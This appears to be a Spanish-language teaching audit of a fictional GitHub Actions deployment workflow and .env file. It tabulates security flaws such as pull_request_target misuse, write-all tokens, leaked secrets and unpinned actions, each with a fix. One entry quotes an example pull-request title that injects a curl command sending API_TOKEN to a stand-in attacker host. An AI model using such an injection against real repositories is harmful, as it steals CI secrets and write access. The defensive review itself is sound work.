# Auditoría de `despliegue.yml` y `.env` (Tema 6)

Revisión del workflow de un equipo ficticio, leído como el pull request que lo agrega. El workflow no se ejecuta.

## Problemas encontrados

| Línea | Problema | Riesgo concreto | Corrección propuesta |
|---|---|---|---|
| `despliegue.yml` 4 | `push:` sin `branches:` | Cualquier push a cualquier rama despliega: una rama a medio hacer o de prueba llega al servidor. | `push:` con `branches: [main]`, y el job de despliegue con `environment: produccion` y la regla de que solo `main` despliega. |
| `despliegue.yml` 5 | `pull_request_target:` | Corre con los secretos y con un token con permisos de escritura del repositorio base, aunque el pull request venga de un fork de un desconocido. | Quitarlo. Para revisar pull requests, usar `pull_request`, que corre sin secretos y con token de solo lectura cuando el PR viene de un fork. |
| `despliegue.yml` 7 | `permissions: write-all` | Si un paso queda comprometido (una acción alterada, un comando inyectado), el token puede cambiar código, releases y paquetes del repositorio. | `permissions: contents: read` arriba del todo, y en cada job solo lo que usa (por ejemplo, `packages: read` para descargar la imagen). |
| `despliegue.yml` 9-10 | `API_TOKEN` escrito en el YAML, en `env:` de todo el workflow | Cualquiera con acceso de lectura al repositorio lo ve, y queda para siempre en el historial de Git. Además llega a todos los pasos, aunque no lo usen. | Borrarlo, rotar el token y guardarlo como secreto del environment. Pasarlo solo al paso que lo usa: `API_TOKEN: ${{ secrets.API_TOKEN }}`. |
| `despliegue.yml` 14 | El job no declara `environment:` | No hay revisor obligatorio ni regla de ramas, y el job no puede leer la configuración ni los secretos propios de un ambiente. | `environment: produccion`, con revisor obligatorio y la regla de que solo `main` despliega. |
| `despliegue.yml` 16 | `actions/checkout@main` | `main` de una acción de terceros cambia en cualquier momento: el workflow corre código distinto cada vez, sin revisión. | Fijar una versión: `actions/checkout@v7` (o, más estricto, el SHA completo de esa versión). |
| `despliegue.yml` 17-18 | Checkout de `github.event.pull_request.head.sha` junto con `pull_request_target` | Construye y ejecuta el código (y el `Dockerfile`) del pull request de un desconocido con los secretos y el token de escritura disponibles. | Quitar `ref:`: el checkout por defecto usa el commit del evento. Y sin `pull_request_target` (línea 5). |
| `despliegue.yml` 22 | `set -x` | Bash imprime cada comando con sus variables ya reemplazadas: los valores sensibles terminan en el log. | Quitarlo. Para depurar, imprimir solo datos no sensibles. |
| `despliegue.yml` 23 | `echo` de `secrets.GITHUB_TOKEN` | GitHub lo tapa con asteriscos, pero no es una garantía: cualquier variación (por ejemplo, la salida de `set -x` o de otro comando) puede dejarlo a la vista. Imprimir un secreto no tiene ningún uso. | Borrar la línea. |
| `despliegue.yml` 24 | `API_TOKEN` impreso en base64 | GitHub solo tapa el valor exacto del secreto: la versión transformada queda legible en el log, y se decodifica en un segundo. | Borrar la línea. Para confirmar que el secreto llegó, imprimir solo si está o no (como `token_configurado=si`). |
| `despliegue.yml` 25 | `env` | Imprime todas las variables de entorno del paso, incluido `API_TOKEN` (línea 10). | Borrar la línea. |
| `despliegue.yml` 29 | `${{ github.event.pull_request.title }}` dentro de `run:` | Inyección de comandos: GitHub reemplaza la expresión antes de que corra Bash, así que un título como `"; curl https://atacante/?t=$API_TOKEN; echo "` se ejecuta como código, con los secretos y el token de escritura. | Pasar el dato por `env:` (`TITULO: ${{ ... }}`) y usar `"$TITULO"` en el script: así es solo texto. |
| `despliegue.yml` 32 | Imagen con la etiqueta `latest` | Cada construcción pisa la anterior: no se sabe qué commit corre en el servidor y no hay a qué versión volver en un rollback. | Etiquetar con el SHA del commit: `api-tareas:$GITHUB_SHA`. |
| `despliegue.yml` 35 | `--env-file .env` | La configuración y el token de producción salen de un archivo del repositorio (ver `.env`). Además el workflow mezcla un token de staging (línea 10) con la configuración de producción. | `-e APP_ENV -e API_TOKEN`, con los valores tomados del environment (`vars.APP_ENV` y `secrets.API_TOKEN`). Agregar un smoke test después de desplegar. |
| `.env` 1-2 | Archivo `.env` con `API_TOKEN` de producción subido al repositorio | El token de producción queda a la vista de cualquiera con acceso de lectura, y sigue en el historial aunque se borre el archivo. | Rotar el token de inmediato. Borrar `.env` del repositorio, agregarlo a `.gitignore` y guardar los valores en el environment `produccion` (variable `APP_ENV`, secreto `API_TOKEN`). |

## Si un secreto ya se filtró

1. Rotarlo: generar uno nuevo, guardarlo en el environment e invalidar el viejo. Borrar la línea no alcanza, porque el valor ya pudo copiarse.
2. Volver a desplegar para que la API arranque con el valor nuevo.
3. Buscar y corregir por dónde se filtró.

La versión corregida del workflow está en `docs/despliegue_seguro.yml`.